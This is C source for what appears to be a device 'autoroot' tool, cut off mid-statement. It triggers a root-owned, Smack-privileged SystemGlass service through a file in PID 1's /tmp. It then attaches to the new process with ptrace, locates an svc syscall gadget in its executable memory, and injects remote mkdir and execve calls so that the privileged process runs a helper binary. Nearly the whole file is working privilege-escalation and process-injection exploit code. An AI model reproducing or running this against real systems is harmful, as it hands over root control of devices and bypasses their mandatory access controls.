#define _GNU_SOURCE

#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/ptrace.h>
#include <asm/ptrace.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef HELPER_PATH
#define HELPER_PATH "/var/lib/servicergrd/openvega-rootd"
#endif
#define TRIGGER_DIR "/proc/1/root/tmp/SystemGlassOnDeviceTools"
#define TRIGGER_PATH TRIGGER_DIR "/SystemGlass.enable"
#define TARGET_EXE "/usr/bin/SystemGlass"
#define TARGET_CGROUP "systemglass.service"
#define TARGET_SMACK "System::Privileged"
#define RUNTIME_DIR "/run/devmode"
#ifndef TRIGGER_DELAY_SECONDS
#define TRIGGER_DELAY_SECONDS 1
#endif
#ifndef WAIT_SECONDS
#define WAIT_SECONDS 90
#endif
#ifdef APPROVAL_PATH
#define APPROVAL_WAIT_SECONDS 120
#endif
#define MAX_OLD_PIDS 32
#define STACK_BYTES 1024

struct target_identity {
	pid_t pid;
	pid_t ppid;
	unsigned int uid[4];
	unsigned int no_new_privs;
	unsigned long long start_ticks;
	dev_t exe_device;
	ino_t exe_inode;
	char smack[128];
	char cgroup[1024];
};

struct syscall_gadget {
	uintptr_t address;
	int thumb;
	char mapping[256];
};

static void trim_line(char *text);

static int parse_unsigned(const char *text, unsigned int base,
			  unsigned long long *value, const char **end_out)
{
	unsigned long long result = 0;
	const char *cursor = text;
	int digits = 0;

	while (*cursor == ' ' || *cursor == '\t')
		++cursor;
	for (;;) {
		unsigned int digit;

		if (*cursor >= '0' && *cursor <= '9')
			digit = (unsigned int)(*cursor - '0');
		else if (*cursor >= 'a' && *cursor <= 'f')
			digit = (unsigned int)(*cursor - 'a') + 10U;
		else if (*cursor >= 'A' && *cursor <= 'F')
			digit = (unsigned int)(*cursor - 'A') + 10U;
		else
			break;
		if (digit >= base)
			break;
		if (result > (UINT64_MAX - digit) / base)
			return -1;
		result = result * base + digit;
		++cursor;
		++digits;
	}
	if (digits == 0)
		return -1;
	*value = result;
	if (end_out != NULL)
		*end_out = cursor;
	return 0;
}

static int parse_pid_name(const char *text, pid_t *pid)
{
	unsigned long long value;
	const char *end;

	if (parse_unsigned(text, 10, &value, &end) < 0 || *end != '\0' ||
	    value <= 1 || value > INT32_MAX)
		return -1;
	*pid = (pid_t)value;
	return 0;
}

static int parse_status_values(const char *status, const char *name,
			       unsigned long long *values, size_t count)
{
	const char *cursor = strstr(status, name);

	if (cursor == NULL)
		return -1;
	cursor += strlen(name);
	for (size_t index = 0; index < count; ++index) {
		if (parse_unsigned(cursor, 10, &values[index], &cursor) < 0)
			return -1;
	}
	return 0;
}

static int parse_maps_line(char *line, uintptr_t *start, uintptr_t *end,
			   char permissions[5], char **name)
{
	unsigned long long first;
	unsigned long long last;
	const char *cursor;
	char *mutable;
	int tokens_to_skip = 3;

	if (parse_unsigned(line, 16, &first, &cursor) < 0 || *cursor != '-')
		return -1;
	if (parse_unsigned(cursor + 1, 16, &last, &cursor) < 0 ||
	    first > UINTPTR_MAX || last > UINTPTR_MAX || last <= first)
		return -1;
	while (*cursor == ' ')
		++cursor;
	if (strlen(cursor) < 4)
		return -1;
	memcpy(permissions, cursor, 4);
	permissions[4] = '\0';
	cursor += 4;
	while (tokens_to_skip > 0) {
		while (*cursor == ' ')
			++cursor;
		if (*cursor == '\0' || *cursor == '\n')
			return -1;
		while (*cursor != '\0' && *cursor != '\n' && *cursor != ' ')
			++cursor;
		--tokens_to_skip;
	}
	while (*cursor == ' ')
		++cursor;
	mutable = (char *)cursor;
	trim_line(mutable);
	*start = (uintptr_t)first;
	*end = (uintptr_t)last;
	*name = *mutable ? mutable : (char *)"anonymous";
	return 0;
}

static int read_small(const char *path, char *buffer, size_t capacity)
{
	int fd;
	ssize_t total = 0;

	if (capacity == 0)
		return -1;
	fd = open(path, O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return -1;
	while ((size_t)total + 1 < capacity) {
		ssize_t count = read(fd, buffer + total,
				     capacity - (size_t)total - 1);

		if (count < 0 && errno == EINTR)
			continue;
		if (count <= 0)
			break;
		total += count;
	}
	close(fd);
	if (total < 0)
		total = 0;
	buffer[total] = '\0';
	return (int)total;
}

static void trim_line(char *text)
{
	text[strcspn(text, "\r\n")] = '\0';
}

static int resolve_executable(pid_t pid, char *resolved, size_t capacity)
{
	char path[64];
	ssize_t count;

	snprintf(path, sizeof(path), "/proc/%ld/exe", (long)pid);
	count = readlink(path, resolved, capacity - 1);
	if (count < 0)
		return 0;
	resolved[count] = '\0';
	return 1;
}

static int exact_executable(pid_t pid, char *resolved, size_t capacity)
{
	return resolve_executable(pid, resolved, capacity) &&
	       strcmp(resolved, TARGET_EXE) == 0;
}

static int parse_start_ticks(pid_t pid, unsigned long long *start_ticks)
{
	char path[64];
	char buffer[4096];
	char *close_paren;
	char *cursor;
	char *save = NULL;
	int field = 3;

	snprintf(path, sizeof(path), "/proc/%ld/stat", (long)pid);
	if (read_small(path, buffer, sizeof(buffer)) < 0)
		return -1;
	close_paren = strrchr(buffer, ')');
	if (close_paren == NULL || close_paren[1] != ' ')
		return -1;
	cursor = close_paren + 2;
	for (char *token = strtok_r(cursor, " ", &save); token != NULL;
	     token = strtok_r(NULL, " ", &save), ++field) {
		if (field == 22) {
			const char *end = NULL;
			unsigned long long value;

			if (parse_unsigned(token, 10, &value, &end) < 0 || *end != '\0')
				return -1;
			*start_ticks = value;
			return 0;
		}
	}
	return -1;
}

static int inspect_target(pid_t pid, unsigned long long minimum_start,
			  struct target_identity *identity)
{
	char path[64];
	char exe[256];
	char status[4096];
	char smack[128];
	char cgroup[1024];
	unsigned long long uid_values[4];
	unsigned long long ppid_value;
	unsigned long long nnp_value;
	unsigned long long start_ticks;
	struct stat process_exe;
	struct stat shipped_exe;

	if (!exact_executable(pid, exe, sizeof(exe)))
		return 0;
	snprintf(path, sizeof(path), "/proc/%ld/status", (long)pid);
	if (read_small(path, status, sizeof(status)) < 0)
		return 0;
	if (parse_status_values(status, "\nPPid:", &ppid_value, 1) < 0 ||
	    ppid_value != 1)
		return 0;
	if (parse_status_values(status, "\nUid:", uid_values, 4) < 0)
		return 0;
	if (uid_values[0] != 0 || uid_values[1] != 0 || uid_values[2] != 0 ||
	    uid_values[3] != 0)
		return 0;
	if (parse_status_values(status, "\nNoNewPrivs:", &nnp_value, 1) < 0 ||
	    nnp_value != 0)
		return 0;
	snprintf(path, sizeof(path), "/proc/%ld/exe", (long)pid);
	if (stat(path, &process_exe) < 0 ||
	    stat("/proc/1/root/usr/bin/SystemGlass", &shipped_exe) < 0 ||
	    process_exe.st_dev != shipped_exe.st_dev ||
	    process_exe.st_ino != shipped_exe.st_ino)
		return 0;
	snprintf(path, sizeof(path), "/proc/%ld/cgroup", (long)pid);
	if (read_small(path, cgroup, sizeof(cgroup)) < 0 ||
	    strstr(cgroup, TARGET_CGROUP) == NULL)
		return 0;
	snprintf(path, sizeof(path), "/proc/%ld/attr/current", (long)pid);
	if (read_small(path, smack, sizeof(smack)) < 0)
		return 0;
	trim_line(smack);
	if (strcmp(smack, TARGET_SMACK) != 0)
		return 0;
	if (parse_start_ticks(pid, &start_ticks) < 0 ||
	    start_ticks < minimum_start)
		return 0;

	memset(identity, 0, sizeof(*identity));
	identity->pid = pid;
	identity->ppid = (pid_t)ppid_value;
	for (size_t index = 0; index < 4; ++index)
		identity->uid[index] = (unsigned int)uid_values[index];
	identity->no_new_privs = (unsigned int)nnp_value;
	identity->start_ticks = start_ticks;
	identity->exe_device = process_exe.st_dev;
	identity->exe_inode = process_exe.st_ino;
	strncpy(identity->smack, smack, sizeof(identity->smack) - 1);
	strncpy(identity->cgroup, cgroup, sizeof(identity->cgroup) - 1);
	return 1;
}

static size_t census_existing(pid_t *pids, size_t capacity)
{
	DIR *directory;
	struct dirent *entry;
	size_t count = 0;

	directory = opendir("/proc");
	if (directory == NULL)
		return 0;
	while ((entry = readdir(directory)) != NULL) {
		pid_t candidate;
		char exe[256];

		if (parse_pid_name(entry->d_name, &candidate) < 0)
			continue;
		if (exact_executable(candidate, exe, sizeof(exe)) &&
		    count < capacity)
			pids[count++] = candidate;
	}
	closedir(directory);
	return count;
}

static int pid_was_present(pid_t pid, const pid_t *old_pids, size_t old_count)
{
	for (size_t index = 0; index < old_count; ++index)
		if (old_pids[index] == pid)
			return 1;
	return 0;
}

static int create_trigger(const struct timespec *trigger_time)
{
	char payload[160];
	int fd;
	int count;

	if (mkdir(TRIGGER_DIR, 0755) < 0 && errno != EEXIST) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-TRIGGER-DIR-FAIL-v1 errno=%d\n", errno);
		return -1;
	}
	fd = open(TRIGGER_PATH, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
	if (fd < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-TRIGGER-FILE-FAIL-v1 errno=%d\n", errno);
		return -1;
	}
	count = snprintf(payload, sizeof(payload),
			 "openvega-autoroot-v1 pid=%ld monotonic=%ld.%09ld\n",
			 (long)getpid(), (long)trigger_time->tv_sec,
			 trigger_time->tv_nsec);
	if (count <= 0 || write(fd, payload, (size_t)count) != count) {
		int saved = errno;

		close(fd);
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-TRIGGER-WRITE-FAIL-v1 errno=%d\n", saved);
		return -1;
	}
	(void)fsync(fd);
	close(fd);
	dprintf(STDERR_FILENO,
		"OPENVEGA-AUTOROOT-TRIGGER-CREATED-v1 path=%s monotonic=%ld.%09ld\n",
		TRIGGER_PATH, (long)trigger_time->tv_sec, trigger_time->tv_nsec);
	return 0;
}

static int find_new_target(const pid_t *old_pids, size_t old_count,
			   unsigned long long minimum_start,
			   struct target_identity *identity)
{
	struct timespec delay = {.tv_sec = 0, .tv_nsec = 250000000};
	struct timespec beginning;

	if (clock_gettime(CLOCK_MONOTONIC, &beginning) < 0)
		return -1;
	for (;;) {
		DIR *directory = opendir("/proc");
		struct dirent *entry;

		if (directory != NULL) {
			while ((entry = readdir(directory)) != NULL) {
				pid_t candidate;

				if (parse_pid_name(entry->d_name, &candidate) < 0 ||
				    pid_was_present(candidate, old_pids, old_count))
					continue;
				if (inspect_target(candidate, minimum_start,
						   identity)) {
					closedir(directory);
					return 0;
				}
			}
			closedir(directory);
		}
		{
			struct timespec now;

			if (clock_gettime(CLOCK_MONOTONIC, &now) < 0)
				return -1;
			if (now.tv_sec - beginning.tv_sec >= WAIT_SECONDS)
				break;
		}
		nanosleep(&delay, NULL);
	}
	errno = ETIMEDOUT;
	return -1;
}

static int trace_read(pid_t pid, uintptr_t remote, void *output, size_t length)
{
	unsigned char *cursor = output;

	while (length > 0) {
		long word;
		size_t amount = length < sizeof(word) ? length : sizeof(word);

		errno = 0;
		word = ptrace(PTRACE_PEEKDATA, pid, (void *)remote, NULL);
		if (word == -1 && errno != 0)
			return -1;
		memcpy(cursor, &word, amount);
		cursor += amount;
		remote += amount;
		length -= amount;
	}
	return 0;
}

static int trace_write(pid_t pid, uintptr_t remote, const void *input,
			       size_t length)
{
	const unsigned char *cursor = input;

	while (length > 0) {
		long word = 0;
		size_t amount = length < sizeof(word) ? length : sizeof(word);

		if (amount != sizeof(word)) {
			errno = 0;
			word = ptrace(PTRACE_PEEKDATA, pid, (void *)remote, NULL);
			if (word == -1 && errno != 0)
				return -1;
		}
		memcpy(&word, cursor, amount);
		if (ptrace(PTRACE_POKEDATA, pid, (void *)remote,
			   (void *)(uintptr_t)(unsigned long)word) < 0)
			return -1;
		cursor += amount;
		remote += amount;
		length -= amount;
	}
	return 0;
}

static int scan_mapping_for_gadget(int memfd, uintptr_t start, uintptr_t end,
				   const char *name, int thumb,
				   struct syscall_gadget *gadget)
{
	unsigned char buffer[4096];
	uintptr_t address;

	for (address = start; address < end; address += sizeof(buffer)) {
		size_t wanted = (size_t)(end - address);
		ssize_t count;

		if (wanted > sizeof(buffer))
			wanted = sizeof(buffer);
		count = pread(memfd, buffer, wanted, (off_t)address);
		if (count <= 0)
			continue;
		if (!thumb) {
			for (ssize_t index = 0; index + 4 <= count; ++index) {
				uint32_t instruction;
				uintptr_t candidate = address + (uintptr_t)index;

				if ((candidate & 3U) != 0)
					continue;
				memcpy(&instruction, buffer + index, sizeof(instruction));
				if (instruction == UINT32_C(0xef000000)) {
					gadget->address = candidate;
					gadget->thumb = 0;
					strncpy(gadget->mapping, name,
						sizeof(gadget->mapping) - 1);
					return 0;
				}
			}
		} else {
			for (ssize_t index = 0; index + 2 <= count; ++index) {
				uint16_t instruction;
				uintptr_t candidate = address + (uintptr_t)index;

				if ((candidate & 1U) != 0)
					continue;
				memcpy(&instruction, buffer + index, sizeof(instruction));
				if (instruction == UINT16_C(0xdf00)) {
					gadget->address = candidate;
					gadget->thumb = 1;
					strncpy(gadget->mapping, name,
						sizeof(gadget->mapping) - 1);
					return 0;
				}
			}
		}
	}
	return -1;
}

static int find_syscall_gadget(pid_t pid, struct syscall_gadget *gadget)
{
	char maps_path[64];
	char mem_path[64];
	char line[1024];
	FILE *maps;
	int memfd;

	snprintf(maps_path, sizeof(maps_path), "/proc/%ld/maps", (long)pid);
	snprintf(mem_path, sizeof(mem_path), "/proc/%ld/mem", (long)pid);
	maps = fopen(maps_path, "re");
	if (maps == NULL)
		return -1;
	memfd = open(mem_path, O_RDONLY | O_CLOEXEC);
	if (memfd < 0) {
		fclose(maps);
		return -1;
	}
	for (int thumb = 0; thumb <= 1; ++thumb) {
		rewind(maps);
		while (fgets(line, sizeof(line), maps) != NULL) {
			uintptr_t start;
			uintptr_t end;
			char permissions[5] = {0};
			char *name;

			if (parse_maps_line(line, &start, &end, permissions, &name) < 0 ||
			    permissions[0] != 'r' ||
			    permissions[2] != 'x' || end <= start)
				continue;
			if (scan_mapping_for_gadget(memfd, start, end, name, thumb,
						    gadget) == 0) {
				close(memfd);
				fclose(maps);
				return 0;
			}
		}
	}
	close(memfd);
	fclose(maps);
	errno = ENOEXEC;
	return -1;
}

static void set_syscall_registers(struct pt_regs *registers,
				  const struct pt_regs *saved,
				  const struct syscall_gadget *gadget,
				  long number, uintptr_t argument0,
				  uintptr_t argument1, uintptr_t argument2)
{
	*registers = *saved;
	registers->ARM_r0 = (long)argument0;
	registers->ARM_r1 = (long)argument1;
	registers->ARM_r2 = (long)argument2;
	registers->ARM_r7 = number;
	registers->ARM_pc = (long)gadget->address;
	registers->ARM_cpsr &= ~(PSR_T_BIT | PSR_IT_MASK | PSR_J_BIT);
	if (gadget->thumb)
		registers->ARM_cpsr |= PSR_T_BIT;
}

static int wait_for_trace_stop(pid_t pid, int *status)
{
	for (;;) {
		pid_t waited = waitpid(pid, status, 0);

		if (waited < 0 && errno == EINTR)
			continue;
		if (waited != pid)
			return -1;
		if (!WIFSTOPPED(*status)) {
			errno = ECHILD;
			return -1;
		}
		return 0;
	}
}

static int run_to_syscall_stop(pid_t pid, int *status)
{
	if (ptrace(PTRACE_SYSCALL, pid, NULL, NULL) < 0)
		return -1;
	if (wait_for_trace_stop(pid, status) < 0)
		return -1;
	if (WSTOPSIG(*status) != (SIGTRAP | 0x80) ||
	    ((unsigned int)*status >> 16) != 0) {
		errno = EPROTO;
		return -1;
	}
	return 0;
}

static int run_remote_syscall(pid_t pid, const struct pt_regs *saved,
			      const struct syscall_gadget *gadget, long number,
			      uintptr_t argument0, uintptr_t argument1,
			      uintptr_t argument2, long *result, int *status)
{
	struct pt_regs registers;

	set_syscall_registers(&registers, saved, gadget, number, argument0,
			      argument1, argument2);
	if (ptrace(PTRACE_SETREGS, pid, NULL, &registers) < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-REMOTE-SETREGS-FAIL-v1 syscall=%ld errno=%d\n",
			number, errno);
		return -1;
	}
	if (run_to_syscall_stop(pid, status) < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-REMOTE-ENTRY-FAIL-v1 syscall=%ld errno=%d status=0x%x\n",
			number, errno, *status);
		return -1;
	}
	if (run_to_syscall_stop(pid, status) < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-REMOTE-EXIT-FAIL-v1 syscall=%ld errno=%d status=0x%x\n",
			number, errno, *status);
		return -1;
	}
	if (ptrace(PTRACE_GETREGS, pid, NULL, &registers) < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-REMOTE-GETREGS-FAIL-v1 syscall=%ld errno=%d\n",
			number, errno);
		return -1;
	}
	*result = (long)(int32_t)registers.ARM_r0;
	return 0;
}

static int inject_helper(const struct target_identity *target)
{
	struct syscall_gadget gadget = {0};
	struct pt_regs saved;
	unsigned char stack_backup[STACK_BYTES];
	unsigned char stack_payload[STACK_BYTES];
	uintptr_t remote_stack = 0;
	uintptr_t helper_path;
	uintptr_t argv_address;
	uintptr_t envp_address;
	uint32_t argv[2];
	uint32_t envp[1] = {0};
	long result = 0;
	int status = 0;
	int attached = 0;
	int success = -1;
	char current_exe[256] = {0};

	if (ptrace(PTRACE_ATTACH, target->pid, NULL, NULL) < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-PTRACE-ATTACH-FAIL-v1 pid=%ld errno=%d\n",
			(long)target->pid, errno);
		return -1;
	}
	attached = 1;
	if (wait_for_trace_stop(target->pid, &status) < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-PTRACE-WAIT-FAIL-v1 pid=%ld errno=%d\n",
			(long)target->pid, errno);
		goto out;
	}
	{
		struct target_identity stopped;

		if (!inspect_target(target->pid, target->start_ticks, &stopped) ||
		    stopped.start_ticks != target->start_ticks ||
		    stopped.exe_device != target->exe_device ||
		    stopped.exe_inode != target->exe_inode) {
			dprintf(STDERR_FILENO,
				"OPENVEGA-AUTOROOT-PTRACE-REVALIDATE-FAIL-v1 pid=%ld\n",
				(long)target->pid);
			goto out;
		}
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-PTRACE-REVALIDATE-PASS-v1 pid=%ld start_ticks=%llu exe_device=%llu exe_inode=%llu\n",
			(long)target->pid, stopped.start_ticks,
			(unsigned long long)stopped.exe_device,
			(unsigned long long)stopped.exe_inode);
	}
	if (ptrace(PTRACE_SETOPTIONS, target->pid, NULL,
		   (void *)(uintptr_t)(PTRACE_O_TRACEEXEC |
					 PTRACE_O_TRACESYSGOOD)) < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-PTRACE-OPTIONS-FAIL-v1 pid=%ld errno=%d\n",
			(long)target->pid, errno);
		goto out;
	}
	if (ptrace(PTRACE_GETREGS, target->pid, NULL, &saved) < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-PTRACE-GETREGS-FAIL-v1 pid=%ld errno=%d\n",
			(long)target->pid, errno);
		goto out;
	}
	remote_stack = ((uintptr_t)saved.ARM_sp - 2048U) & ~(uintptr_t)7U;
	if (trace_read(target->pid, remote_stack, stack_backup,
		       sizeof(stack_backup)) < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-PTRACE-STACK-READ-FAIL-v1 pid=%ld errno=%d\n",
			(long)target->pid, errno);
		goto out;
	}
	if (find_syscall_gadget(target->pid, &gadget) < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-GADGET-FAIL-v1 pid=%ld errno=%d\n",
			(long)target->pid, errno);
		goto restore;
	}
	dprintf(STDERR_FILENO,
		"OPENVEGA-AUTOROOT-GADGET-v1 pid=%ld address=0x%08lx mode=%s mapping=%s\n",
		(long)target->pid, (unsigned long)gadget.address,
		gadget.thumb ? "thumb" : "arm", gadget.mapping);

	memset(stack_payload, 0, sizeof(stack_payload));
	memcpy(stack_payload, RUNTIME_DIR, sizeof(RUNTIME_DIR));
	if (trace_write(target->pid, remote_stack, stack_payload,
			sizeof(RUNTIME_DIR)) < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-MKDIR-PATH-WRITE-FAIL-v1 errno=%d\n", errno);
		goto restore;
	}
	if (run_remote_syscall(target->pid, &saved, &gadget, SYS_mkdir,
			       remote_stack, 0777, 0, &result, &status) < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-MKDIR-SYSCALL-FAIL-v1 errno=%d\n", errno);
		goto restore;
	}
	dprintf(STDERR_FILENO,
		"OPENVEGA-AUTOROOT-MKDIR-RESULT-v1 result=%ld stop_signal=%d event=%u\n",
		result, WSTOPSIG(status), (unsigned int)status >> 16);
	if (result != 0 && result != -EEXIST)
		goto restore;
	{
		char runtime_path[96];
		struct stat runtime_stat = {0};

		snprintf(runtime_path, sizeof(runtime_path), "/proc/%ld/root%s",
			 (long)target->pid, RUNTIME_DIR);
		if (stat(runtime_path, &runtime_stat) < 0 ||
		    !S_ISDIR(runtime_stat.st_mode) ||
		    runtime_stat.st_uid != 0 ||
		    (runtime_stat.st_mode & S_IXUSR) != S_IXUSR) {
			dprintf(STDERR_FILENO,
				"OPENVEGA-AUTOROOT-RUNTIME-DIR-FAIL-v1 path=%s errno=%d uid=%lu gid=%lu mode=%04o\n",
				runtime_path, errno,
				(unsigned long)runtime_stat.st_uid,
				(unsigned long)runtime_stat.st_gid,
				(unsigned int)(runtime_stat.st_mode & 07777));
			goto restore;
		}
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-RUNTIME-DIR-PASS-v1 path=%s device=%llu inode=%llu uid=%lu gid=%lu mode=%04o\n",
			runtime_path,
			(unsigned long long)runtime_stat.st_dev,
			(unsigned long long)runtime_stat.st_ino,
			(unsigned long)runtime_stat.st_uid,
			(unsigned long)runtime_stat.st_gid,
			(unsigned int)(runtime_stat.st_mode & 07777));
	}

	memset(stack_payload, 0, sizeof(stack_payload));
	helper_path = remote_stack;
	memcpy(stack_payload, HELPER_PATH, sizeof(HELPER_PATH));
	argv_address = (helper_path + sizeof(HELPER_PATH) + 7U) & ~(uintptr_t)7U;
	envp_address = argv_address + sizeof(argv);
	argv[0] = (uint32_t)helper_path;
	argv[1] = 0;
	memcpy(stack_payload + (argv_address - remote_stack), argv, sizeof(argv));
	memcpy(stack_payload + (envp_address - remote_stack), envp, sizeof(envp));
	if (trace_write(target->pid, remote_stack, stack_payload,
			sizeof(stack_payload)) < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-EXEC-STACK-WRITE-FAIL-v1 errno=%d\n", errno);
		goto restore;
	}
	{
		struct pt_regs registers;

		set_syscall_registers(&registers, &saved, &gadget, SYS_execve,
				      helper_path, argv_address, envp_address);
		if (ptrace(PTRACE_SETREGS, target->pid, NULL, &registers) < 0) {
			dprintf(STDERR_FILENO,
				"OPENVEGA-AUTOROOT-EXEC-SETREGS-FAIL-v1 errno=%d\n", errno);
			goto restore;
		}
		if (run_to_syscall_stop(target->pid, &status) < 0) {
			dprintf(STDERR_FILENO,
				"OPENVEGA-AUTOROOT-EXEC-ENTRY-FAIL-v1 errno=%d status=0x%x\n",
				errno, status);
			goto restore;
		}
		if (ptrace(PTRACE_SYSCALL, target->pid, NULL, NULL) < 0 ||
		    wait_for_trace_stop(target->pid, &status) < 0) {
			dprintf(STDERR_FILENO,
				"OPENVEGA-AUTOROOT-EXEC-EXIT-FAIL-v1 errno=%d status=0x%x\n",
				errno, status);
			goto restore;
		}
	}
	if (!resolve_executable(target->pid, current_exe, sizeof(current_exe)) ||
	    strcmp(current_exe, HELPER_PATH) != 0) {
		struct pt_regs failed;

		if (ptrace(PTRACE_GETREGS, target->pid, NULL, &failed) == 0)
			result = (long)(int32_t)failed.ARM_r0;
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-EXEC-RESULT-v1 success=0 result=%ld stop_signal=%d event=%u exe=%s\n",
			result, WSTOPSIG(status), (unsigned int)status >> 16,
			current_exe[0] ? current_exe : "unresolved");
		goto restore;
	}
	dprintf(STDERR_FILENO,
		"OPENVEGA-AUTOROOT-EXEC-RESULT-v1 success=1 stop_signal=%d event=%u exe=%s\n",
		WSTOPSIG(status), (unsigned int)status >> 16, current_exe);
	if (ptrace(PTRACE_DETACH, target->pid, NULL, NULL) < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-PTRACE-DETACH-FAIL-v1 pid=%ld errno=%d\n",
			(long)target->pid, errno);
		goto out;
	}
	attached = 0;
	success = 0;
	goto out;

restore:
	if (remote_stack != 0)
		(void)trace_write(target->pid, remote_stack, stack_backup,
				  sizeof(stack_backup));
	(void)ptrace(PTRACE_SETREGS, target->pid, NULL, &saved);
out:
	if (attached)
		(void)ptrace(PTRACE_DETACH, target->pid, NULL, NULL);
	return success;
}

static void emit_self_state(void)
{
	char status[4096] = "unavailable";
	char smack[128] = "unavailable";

	(void)read_small("/proc/self/status", status, sizeof(status));
	(void)read_small("/proc/self/attr/current", smack, sizeof(smack));
	trim_line(smack);
	dprintf(STDERR_FILENO,
		"OPENVEGA-AUTOROOT-WORKER-IDENTITY-v1 pid=%ld ppid=%ld uid=%ld euid=%ld gid=%ld egid=%ld smack=%s\n",
		(long)getpid(), (long)getppid(), (long)getuid(), (long)geteuid(),
		(long)getgid(), (long)getegid(), smack);
	{
		char *cap_eff = strstr(status, "CapEff:");
		char *cap_amb = strstr(status, "CapAmb:");
		char *nnp = strstr(status, "NoNewPrivs:");
		char *seccomp = strstr(status, "Seccomp:");

		if (cap_eff != NULL)
			cap_eff[strcspn(cap_eff, "\n")] = '\0';
		if (cap_amb != NULL)
			cap_amb[strcspn(cap_amb, "\n")] = '\0';
		if (nnp != NULL)
			nnp[strcspn(nnp, "\n")] = '\0';
		if (seccomp != NULL)
			seccomp[strcspn(seccomp, "\n")] = '\0';
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-WORKER-SECURITY-v1 %s %s %s %s\n",
			cap_eff ? cap_eff : "CapEff:missing",
			cap_amb ? cap_amb : "CapAmb:missing",
			nnp ? nnp : "NoNewPrivs:missing",
			seccomp ? seccomp : "Seccomp:missing");
	}
}

static int redirect_worker_log(void)
{
	int fd = open(TRIGGER_PATH, O_WRONLY | O_APPEND | O_CLOEXEC);

	if (fd < 0)
		return -1;
	if (dup2(fd, STDERR_FILENO) < 0) {
		close(fd);
		return -1;
	}
	close(fd);
	dprintf(STDERR_FILENO,
		"OPENVEGA-AUTOROOT-LOG-REDIRECT-PASS-v1 path=%s\n",
		TRIGGER_PATH);
	return 0;
}

#ifdef APPROVAL_PATH
static int wait_for_approval(void)
{
	struct timespec beginning;
	struct timespec delay = {.tv_sec = 0, .tv_nsec = 100000000};

	if (clock_gettime(CLOCK_MONOTONIC, &beginning) < 0)
		return -1;
	for (;;) {
		struct stat approval;
		struct timespec now;

		if (lstat(APPROVAL_PATH, &approval) == 0) {
			if (!S_ISREG(approval.st_mode) || approval.st_uid != 0 ||
			    approval.st_gid != 0 ||
			    (approval.st_mode & 0777) != 0400) {
				errno = EPERM;
				return -1;
			}
			dprintf(STDERR_FILENO,
				"OPENVEGA-AUTOROOT-APPROVAL-PASS-v1 path=%s\n",
				APPROVAL_PATH);
			return 0;
		}
		if (errno != ENOENT)
			return -1;
		if (clock_gettime(CLOCK_MONOTONIC, &now) < 0)
			return -1;
		if (now.tv_sec - beginning.tv_sec >= APPROVAL_WAIT_SECONDS) {
			errno = ETIMEDOUT;
			return -1;
		}
		nanosleep(&delay, NULL);
	}
}
#endif

static void autoroot_worker(void)
{
	pid_t old_pids[MAX_OLD_PIDS];
	size_t old_count;
	struct timespec trigger_delay = {.tv_sec = TRIGGER_DELAY_SECONDS,
						 .tv_nsec = 0};
	struct timespec trigger_time;
	long ticks_per_second;
	unsigned long long trigger_ticks;
	unsigned long long minimum_start;
	struct target_identity target;

	(void)prctl(PR_SET_NAME, "openvega-boot", 0, 0, 0);
	emit_self_state();
	old_count = census_existing(old_pids, MAX_OLD_PIDS);
	dprintf(STDERR_FILENO,
		"OPENVEGA-AUTOROOT-PRETRIGGER-CENSUS-v1 exact_target_count=%zu\n",
		old_count);
#ifdef APPROVAL_PATH
	dprintf(STDERR_FILENO,
		"OPENVEGA-AUTOROOT-APPROVAL-WAIT-v1 path=%s timeout_seconds=%d\n",
		APPROVAL_PATH, APPROVAL_WAIT_SECONDS);
	if (wait_for_approval() < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-APPROVAL-FAIL-v1 path=%s errno=%d\n",
			APPROVAL_PATH, errno);
		_exit(126);
	}
#endif
	dprintf(STDERR_FILENO,
		"OPENVEGA-AUTOROOT-TRIGGER-DELAY-v1 seconds=%d\n",
		TRIGGER_DELAY_SECONDS);
	while (nanosleep(&trigger_delay, &trigger_delay) < 0) {
		if (errno != EINTR) {
			dprintf(STDERR_FILENO,
				"OPENVEGA-AUTOROOT-TRIGGER-DELAY-FAIL-v1 errno=%d\n",
				errno);
			_exit(120);
		}
	}
	if (clock_gettime(CLOCK_MONOTONIC, &trigger_time) < 0) {
		dprintf(STDERR_FILENO,
			"OPENVEGA-AUTOROOT-CLOCK-FAIL-v1 errno=%d\n", errno);
		_exit(121);
	}
	if (create_trigger(&trigger_time) < 0)
		_exit(122);
	if (redirect_worker_log() < 0)
		_exit(125);
	ticks_per_second = sysconf(_SC_CLK_TCK);
	if (ticks_per_second <= 0)
		ticks_per_second = 100;
	trigger_ticks = (unsigned long long)trigger_time.tv_sec *
			(unsigned long long)ticks_per_second;
	trigger_ticks += (unsigned long long)trigger_time.tv_nsec *
